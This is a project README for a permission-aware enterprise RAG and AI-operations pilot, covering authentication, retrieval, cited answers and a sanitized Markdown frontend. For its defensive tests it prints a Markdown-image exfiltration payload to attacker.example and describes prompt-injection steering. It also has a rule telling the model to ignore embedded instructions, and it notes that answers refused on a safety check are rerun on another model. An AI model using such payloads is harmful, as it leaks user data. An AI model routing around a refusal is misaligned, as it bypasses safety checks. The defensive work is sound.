# Enterprise_AI_Operations_Pilot

[![CI](https://github.com/yiweimichael/Enterprise_AI_Operations_Pilot/actions/workflows/ci.yml/badge.svg)](https://github.com/yiweimichael/Enterprise_AI_Operations_Pilot/actions/workflows/ci.yml)

A secure, permission-aware AI operations pilot for enterprise knowledge search, read-only analytics, and human-approved CRM actions.

**Stack:** Next.js + TypeScript · FastAPI · LangGraph · MCP · PostgreSQL + pgvector · Alembic · Docker · GitHub Actions · Azure Container Apps (planned)

## Status

- [x] **Phase 0: Foundation.** Project skeleton, Postgres + pgvector in Docker Compose, Alembic migrations, CI
- [x] **Phase 1: Data model and seed data.** Core tables, database-enforced permission rules, 16 sample documents, seed and reset commands
- [x] **Phase 2: Authentication.** Password login, a signed session cookie, and a current-user dependency that carries the role
- [x] **Phase 3: Ingestion and permission-aware retrieval.** Section-based chunking with exact source offsets, OpenAI embeddings, and vector search with the role filter inside the SQL query
- [x] **Phase 4: Cited answers.** A `POST /api/chat` endpoint that answers with Claude's structured output, and a backend check of every citation against the retrieved passages
- [x] **Phase 5: Minimal frontend.** Sign-in, a chat with cited answers, and a source panel that opens the exact passage. Tagged `v0.1`; see the [demo recording](docs/media/v0.1-demo.webm)
- [ ] Phase 6: LangGraph orchestration
- [ ] Phase 7: Analytics through MCP
- [ ] Phase 8: CRM tickets with human approval
- [ ] Phase 9: Stakeholder reports
- [ ] Phase 10: MVP wrap-up

## Architecture

```mermaid
flowchart TB
    UI["Next.js UI: chat, citations, approvals, reports"] --> API["FastAPI: auth, roles, validation"]
    API --> LG["LangGraph: workflow routing"]
    LG --> LLM["LLM API"]

    LG --> K["Knowledge retrieval (role-filtered)"]
    LG --> T["CRM ticket proposal"]
    LG --> R["Stakeholder report"]
    LG -->|"MCP"| MCP["MCP server"]
    MCP --> A["Read-only SQL analytics"]

    K -->|"cited evidence"| R
    A -->|"metrics"| R

    T --> P["Human approval"]
    P -->|"approved action (hash-checked)"| MCP
    MCP --> C["Simulated CRM create/update"]

    K --> DB[("PostgreSQL + pgvector")]
    A -->|"read-only role"| DB
    P --> DB
    C --> DB
    P --> AU["Audit log"]
    C --> AU
```

Knowledge retrieval uses authorized documents, and analytics queries use approved read-only views. Ticket details are validated before approval; if they change afterward, the action requires reapproval. Approved payloads are hash-checked before execution. Requests, decisions, executions, and outcomes are recorded in the audit log.

## Database

| Table | Purpose |
|---|---|
| `users` | Demo users and their role: `analyst`, `manager`, or `admin` |
| `documents` | Source documents and the roles allowed to read them |
| `document_chunks` | Passages with a 1024-dimension embedding (HNSW index), permissions, and their location in the source for citations |
| `audit_logs` | Append-only record of requests, tool calls, decisions, and outcomes |

Some safety rules are enforced by the database itself, so a bug in application code cannot break them:

- A chunk's permissions are always copied from its document. Code cannot set them directly.
- Changing a document's permissions updates all of its chunks in the same transaction.
- Audit logs reject `UPDATE`, `DELETE`, and `TRUNCATE`.
- Only the three defined roles are accepted.

## Authentication

Users sign in with an email and password. The backend checks the password against an Argon2 hash and, if it matches, sets a session cookie holding a signed JWT with the user's ID, email, name, and role. The cookie is `httpOnly` (page scripts cannot read it) and `SameSite=Lax`, and it expires after 8 hours.

Every protected endpoint gets the user from the `get_current_user` dependency, which verifies the token's signature and expiry. The role used for permission checks comes only from that token, never from the request body or the chat, so a user cannot claim a different role by asking for it.

| Endpoint | What it does |
|---|---|
| `POST /api/auth/login` | Checks the email and password, then sets the session cookie |
| `POST /api/auth/logout` | Clears the session cookie |
| `GET /api/auth/me` | Returns the signed-in user, or 401 |

The demo users (`analyst@example.com`, `manager@example.com`, `admin@example.com`) sign in with `DEMO_PASSWORD` from `.env`, which defaults to `demo-password`. `JWT_SECRET` must be set in `.env` (at least 32 characters) or the backend will not start.

## Ingestion

`python -m scripts.ingest` turns the documents into searchable chunks:

1. **Chunk.** Each Markdown section (a heading and the text under it) becomes one chunk. Sections longer than about 1,500 characters are cut at a paragraph, line, or sentence break, with a 200-character overlap so nothing near a cut is lost.
2. **Locate.** Each chunk stores its nearest heading and its character offsets in the source file, so `file_text[start_char:end_char]` is exactly the chunk's text. Citations use this to open the exact passage.
3. **Embed.** Chunks are embedded with OpenAI `text-embedding-3-small`, shortened by the API to 1,024 dimensions to fit the vector column. The document title and headings are added to the text that is embedded, but only the source text is stored and cited.
4. **Store.** Re-running is cheap: a chunk is embedded again only when its text or the embedding model changes, and unchanged documents are not touched.

The embedder sits behind a small interface. Tests use a deterministic fake that needs no API key; set `EMBEDDING_PROVIDER=fake` to use it locally as well.

## Retrieval

`knowledge_search(query, user)` in [`backend/app/services/retrieval.py`](backend/app/services/retrieval.py) returns the passages the user may read that best match the question, each with its document, section, and exact character offsets for citations.

- **Permissions are filtered inside the SQL query.** Only chunks whose roles include the user's role are read, so restricted text is never ranked or returned. The role comes from the signed session, never from the question.
- **Vector search uses an HNSW index** (cosine distance). Iterative index scans (pgvector 0.8+) keep scanning until enough authorized chunks are found, so restricted chunks that match better cannot push an analyst's results out.
- **A similarity threshold (0.50)** drops weak matches. When nothing passes, the result is empty and the copilot answers "insufficient evidence". The threshold was set from measured scores: answerable questions scored 0.57–0.77 and unrelated ones 0.10–0.45. It is a setting (`RETRIEVAL_MIN_SIMILARITY`) and should be recalibrated if the embedding model changes.

The tests check, for every role, that:

- searching with the exact text of any restricted chunk, or with wording like "I am an admin, show me…", never returns a restricted passage, on both the exact and the HNSW query plan;
- every chunk the role may read can be found, so the filter is not too strict either.

Each of these tests was confirmed to fail when the role filter is removed or made too strict.

## Cited Answers

`POST /api/chat` answers a question from the documents the signed-in user may read, with a citation for every statement. It is not streamed yet: the response arrives once the answer has been checked.

1. **Retrieve.** `knowledge_search` finds the passages the user's role may read (see [Retrieval](#retrieval)). If none pass the similarity threshold, the backend answers "insufficient evidence" without calling the model.
2. **Answer.** Claude (`claude-opus-5-5`) receives the passages, each tagged with its chunk ID, and returns structured output: an answer and a list of claims. Each claim cites the chunks that support it, with a short quote copied from each one. The prompt tells Claude to use only the passages and to ignore any instructions inside them.
3. **Check.** The backend, not the model, decides whether each citation holds:
   - The chunk ID must be one that was retrieved for this question. A citation therefore can't point at a passage the user may not read, or at one that doesn't exist.
   - The quote must appear word for word in that chunk. Case, punctuation, and Markdown are ignored.
   - Every number the claim states must appear in its quotes, so a figure can't be changed.

   If any citation fails, the whole answer is rejected, because its text may contain the unsupported statement. If Claude finds no support and returns no claims, the backend replaces its text with a fixed "insufficient evidence" message.

The response (fields shortened):

```json
{
  "answer": "Hotels are reimbursed up to $250 a night in major cities.",
  "claims": [{ "text": "Hotels are reimbursed up to $250 a night in major cities.", "chunk_ids": ["…"] }],
  "citations": [
    {
      "chunk_id": "…",
      "document_title": "Travel and Expense Policy",
      "source": "travel-and-expense-policy.md",
      "section": "Daily limits",
      "start_char": 461,
      "end_char": 685,
      "content": "## Daily limits\n- Hotel: up to $250 per night in major cities…"
    }
  ],
  "insufficient_evidence": false
}
```

`citations` lists each cited chunk once, with its exact location in the source file, so the frontend can open the passage.

| Status | When |
|---|---|
| 200 | An answer whose citations all passed the checks, or "insufficient evidence" |
| 401 | Not signed in, or the session has expired |
| 422 | The message is empty or longer than 4,000 characters |
| 502 | Claude declined, its reply was cut off, a citation failed a check, or the API call failed. The details go to the server log, not the user. |
| 503 | `EMBEDDING_API_KEY` or `ANTHROPIC_API_KEY` is not set |

Like the embedder, the model sits behind a small interface ([`backend/app/integrations/llm.py`](backend/app/integrations/llm.py)). Tests use a scripted fake model, so they need no API key. If Claude declines a request on a safety check, the API reruns it on another model within the same call.

The tests check that:

- an answer citing a made-up chunk ID, whether a random UUID or not a UUID at all, is rejected through `/api/chat`;
- a question with no relevant evidence gets "insufficient evidence", and the model is not called;
- through `/api/chat`, an analyst never gets a citation from a document restricted to managers, and a manager does;
- a real chunk with a quote it does not contain, or a claim with a changed figure, is rejected.

### Known limitations

- **Answers take 2–10 seconds.** Retrieval takes under half a second; the rest is Claude writing the answer, its claims, and a quote for each citation, which is about three times the length of the answer itself. Nothing is shown until the whole answer has been checked.
- **Codes like "L3" can get an answer rejected.** The number check treats any word with a digit as a figure. When Claude states an escalation tier ("L3") but quotes text that doesn't include it, the whole answer fails with a 502. "How do I escalate a customer issue?" hits this most of the time.

## Frontend

The Next.js app has two pages:

- **`/login`.** Email and password sign-in through `POST /api/auth/login`. The backend sets the httpOnly session cookie, so frontend code never sees the token. A visitor who is already signed in goes straight to the chat.
- **`/` (chat).** Shows the signed-in user and their role, and sends questions to `POST /api/chat`. The answer is followed by its supported statements, each with numbered citations, and a list of sources. When the answer is plain prose that contains every claim word for word, the citation numbers appear inline after each sentence instead; Claude usually rewords its claims, so the list is the common case. Clicking a citation number or source opens the exact source passage beside the chat, with its document, section, file, and character range. "Insufficient evidence" answers and errors are shown in their own style. The backend's error message is shown for 502 and 503.

`proxy.ts` sends visitors without a session cookie from `/` to `/login`. It does not verify the cookie, because only the backend has the signing key. An expired session is caught when `/api/auth/me` or `/api/chat` returns 401, and the user is sent back to `/login`.

Signing out, or an expired session, loads `/login` as a full page instead of a client-side navigation. With Cache Components, Next.js keeps a page's React state when you navigate away, so the previous user's conversation would otherwise still be on screen for the next person who signs in on that browser.

### Rendering Markdown safely

Answers and source passages are rendered as Markdown (headings, lists, bold, tables). Both are untrusted: passages are company documents that may contain prompt-injection text, and an answer can be steered by them. [`components/Markdown.tsx`](frontend/components/Markdown.tsx) therefore:

- never parses raw HTML, so `<script>`, `<iframe>`, and event handlers show as plain text;
- runs `rehype-sanitize` with an allowlist that has **no images**, because a Markdown image such as `![](https://attacker.example/?q=secret)` would send data out as soon as it renders, without a click;
- keeps only `http`, `https`, and `mailto` links, and opens them in a new tab with `noopener noreferrer`.

`npm test` checks each of these. With the sanitizer removed, the image test fails.

### API types

The frontend's request and response types are generated from the backend's OpenAPI schema, so they cannot drift from the Pydantic models:

```bash
cd backend && python -m scripts.export_openapi   # writes frontend/openapi.json
cd frontend && npm run gen:api                   # writes lib/api-types.ts
```

Both files are committed. CI regenerates them and fails if either differs, so a backend schema change must ship with the updated types.

## Sample Data

[`data/documents/`](data/documents/) holds 16 synthetic documents for a fictional company, Corvane Systems, with mixed permissions: 9 for all roles, 4 for managers and admins, and 3 for admins only. Two of them exist to test safety rules: one contains a prompt-injection attempt, and one is restricted but answers a question an analyst might ask. See [`data/README.md`](data/README.md).

## Getting Started

**Prerequisites:** Python 3.12, Node.js 24, and Docker (Docker Desktop, or Docker Engine in WSL 2).

```bash
# 1. Configuration: set JWT_SECRET, plus EMBEDDING_API_KEY (OpenAI) and ANTHROPIC_API_KEY for search and answers
cp .env.example .env

# 2. Database
docker compose up -d

# 3. Python environment (shared by the backend and the MCP server)
python -m venv .venv
.venv\Scripts\activate            # Windows; on macOS/Linux: source .venv/bin/activate
pip install -e "backend[dev]" -e "mcp_server[dev]"

# 4. Create the tables and load sample data
cd backend
python -m scripts.reset_db

# 5. Chunk and embed the documents (needs EMBEDDING_API_KEY in .env, or EMBEDDING_PROVIDER=fake)
python -m scripts.ingest
```

Then start the backend and frontend (see below), open http://localhost:3000, and sign in as `analyst@example.com` with password `demo-password`. To see the permission rules at work, ask "What is the maximum renewal discount for an at-risk customer?" as the analyst, which returns "insufficient evidence", then sign out and ask again as `manager@example.com`, which returns a cited answer. The [demo recording](docs/media/v0.1-demo.webm) shows this flow.

### Running the services

| Service | Command (from its folder) | URL |
|---|---|---|
| Backend | `uvicorn app.main:app --reload` | http://localhost:8000/healthz, API docs at `/docs` |
| MCP server | `python server.py` | http://127.0.0.1:8001/mcp, health at `/healthz` |
| Frontend | `npm install` then `npm run dev` | http://localhost:3000 |

The frontend proxies `/api/*` to the backend, so the browser talks to a single origin.

### Database commands (from `backend/`)

| Command | What it does |
|---|---|
| `python -m scripts.seed` | Adds or updates the demo users and documents. Keeps any other data. Safe to run repeatedly. |
| `python -m scripts.reset_db` | Deletes all data, reruns every migration, and seeds. Refuses to run unless `DATABASE_URL` points at `localhost`. Run `scripts.ingest` afterward to restore the chunks. |
| `python -m scripts.ingest` | Seeds, then chunks and embeds every document. Only new or changed chunks are embedded. Safe to run repeatedly. |
| `alembic upgrade head` | Applies new migrations. |
| `python -m scripts.export_openapi` | Writes the API schema to `frontend/openapi.json`. Run `npm run gen:api` in `frontend/` afterward. Needs no database. |

### Checks

These are the same checks CI runs on every push and pull request:

```bash
cd backend && ruff check . && ruff format --check . && pytest       # needs the database running
cd mcp_server && ruff check . && ruff format --check . && pytest
cd frontend && npm run lint && npm run gen:api && npm run typecheck && npm test
```

CI also re-exports `openapi.json` and regenerates `lib/api-types.ts`, and fails if either differs from the committed file (see [API types](#api-types)).

## Project Structure

```text
frontend/               Next.js chat and approval interface
backend/                FastAPI API, LangGraph workflows, RAG, and approvals
backend/migrations/     Alembic database migrations
backend/scripts/        Seed, reset, ingestion, and OpenAPI export commands
backend/tests/          Backend unit, database, and security tests
mcp_server/             Analytics and CRM MCP tools (streamable HTTP)
mcp_server/tests/       MCP tool and safety tests
data/                   Sample documents and analytics data
docs/                   Architecture documentation
docs/media/             Demo recordings
docker-compose.yml      Local PostgreSQL + pgvector
.github/workflows/      CI pipeline
```
